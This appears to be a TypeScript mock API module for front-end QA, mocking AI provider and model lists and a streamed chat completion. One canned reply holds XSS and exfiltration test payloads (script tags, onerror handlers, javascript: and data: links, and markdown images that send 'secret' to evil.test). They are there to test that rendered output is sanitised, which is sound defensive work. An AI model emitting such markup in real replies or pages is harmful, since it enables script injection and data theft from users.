import { z } from 'zod'
import type { AiModel, AiProvider, AiProviderName } from '@entities/ai/ai.type'
import { createErrorBody } from '@shared/api/api-envelope'
import { type MockApi, respond, respondError } from './mock-route'
import type { MockSwitches } from './session'

const CHUNK_PATTERN = /[\s\S]{1,24}/g
const MODELS_PATH = /^\/api\/ai\/([a-z]+)\/models(\/refresh)?$/
const STREAM_PATH = '/api/ai/completions/stream'

const chatRequestSchema = z.object({ provider: z.string(), modelId: z.string(), messages: z.array(z.unknown()).min(1) })

const MARKDOWN_REPLY = `이번 달 일정을 정리했습니다.

## 이번 주 요약

| 날짜 | 일정 | 그룹 | 비고 |
| --- | --- | --- | --- |
| 오늘 | 팀 스탠드업 | 업무 | 10:00 |
| 오늘 | 저녁 약속 | 가족 | 19:30 |
| 이번 달 중순 | 아주 긴 셀 내용이 들어가서 표가 패널 폭을 넘어 가로로 스크롤되는지 확인하기 위한 열 | 업무 | 확인 필요 |

\`\`\`text
[오늘 날짜] 기준으로 계산했습니다.
\`\`\`

- 첫째 항목
- 둘째 항목 **강조** 와 \`inline code\`

> 컨텍스트에 없는 일정은 알려 드릴 수 없습니다.`

const HTML_REPLY = `HTML 이 섞인 답변입니다.

<script>window.__qaPwned = 1</script>

<img src=x onerror="window.__qaPwned = 2">

<iframe src="https://evil.test/frame"></iframe>

<a href="javascript:window.__qaPwned=4">a 태그 링크</a>

[자바스크립트 링크](javascript:window.__qaPwned=3)

[데이터 링크](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)

![유출 이미지](https://evil.test/leak?d=secret)

![![](x)중첩 이미지](https://evil.test/nested?d=secret)

!![![](a)이중 중첩](https://evil.test/double?d=secret)

**굵게** 와 <u>밑줄</u> 과 <kbd>Ctrl</kbd>

HTML 답변 끝`

const REPLIES = { markdown: MARKDOWN_REPLY, html: HTML_REPLY }

const PROVIDERS = [
    { id: 1, provider: 'anthropic', displayName: 'Anthropic' },
    { id: 2, provider: 'codex', displayName: 'Codex (ChatGPT 계정)' },
] as const satisfies Pick<AiProvider, 'id' | 'provider' | 'displayName'>[]

const MODELS = new Map<string, AiModel[]>([
    [
        'anthropic',
        [
            { modelId: 'mock-large', displayName: 'Mock Large' },
            { modelId: 'mock-small', displayName: 'Mock Small' },
            { modelId: 'mock-long-name', displayName: 'Mock Extended Context Model With A Very Long Display Name (preview)' },
        ],
    ],
    [
        'codex',
        [
            { modelId: 'mock-code', displayName: 'Mock Code' },
            { modelId: 'mock-code-mini', displayName: 'Mock Code Mini' },
        ],
    ],
] satisfies [AiProviderName, AiModel[]][])

const createProviders = (status: AiProvider['status']): AiProvider[] =>
    PROVIDERS.map((provider) => ({
        ...provider,
        authType: 'oauth',
        status,
        statusDetail: null,
        lastUsedAt: null,
        createdAt: '2026-01-01T00:00:00.000Z',
    }))

const createFrame = (event: string, data: unknown) => `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`

async function* writeReply({ aiReply, streamDelay, failed }: MockSwitches) {
    const chunks = REPLIES[aiReply].match(CHUNK_PATTERN) ?? []
    const failedIndex = failed.includes('ai-stream-mid') ? Math.floor(chunks.length / 2) : -1

    for (const [index, text] of chunks.entries()) {
        yield createFrame('delta', { text })
        await Bun.sleep(streamDelay)
        if (index === failedIndex) {
            yield createFrame('error', createErrorBody('AI_COMPLETION_FAILED', 'mock failure: ai-stream-mid').error)
            return
        }
    }
    yield createFrame('done', {})
}

const createStream = (switches: MockSwitches) => {
    const frames = writeReply(switches)
    const encoder = new TextEncoder()

    return new ReadableStream<Uint8Array>({
        pull: async (controller) => {
            const { done, value } = await frames.next()
            if (done) controller.close()
            else controller.enqueue(encoder.encode(value))
        },
        cancel: async () => {
            await frames.return()
        },
    })
}

const answerStream = (body: unknown, switches: MockSwitches) => {
    if (switches.failed.includes('ai-stream')) return respondError(500, 'AI_COMPLETION_FAILED')
    if (!chatRequestSchema.safeParse(body).success) return respondError(400, 'VALIDATION_ERROR')

    return new Response(createStream(switches), { headers: { 'Content-Type': 'text/event-stream; charset=utf-8', 'Cache-Control': 'no-cache' } })
}

export const aiApi: MockApi = {
    routeNames: [
        [/^\/api\/ai\/providers$/, 'ai-providers'],
        [/^\/api\/ai\/[a-z]+\/models\/refresh$/, 'ai-models-refresh'],
        [/^\/api\/ai\/[a-z]+\/models$/, 'ai-models'],
        [/^\/api\/ai\/completions\/stream$/, 'ai-stream'],
    ],
    answer: ({ method, path, body, switches }) => {
        if (method === 'GET' && path === '/api/ai/providers') {
            return respond(switches.empty.includes('ai-providers') ? [] : createProviders(switches.aiStatus))
        }
        if (method === 'POST' && path === STREAM_PATH) return answerStream(body, switches)

        const provider = MODELS_PATH.exec(path)?.[1]
        if (provider === undefined) return null
        return respond(switches.empty.includes('ai-models') ? [] : (MODELS.get(provider) ?? []))
    },
    reset: () => undefined,
}
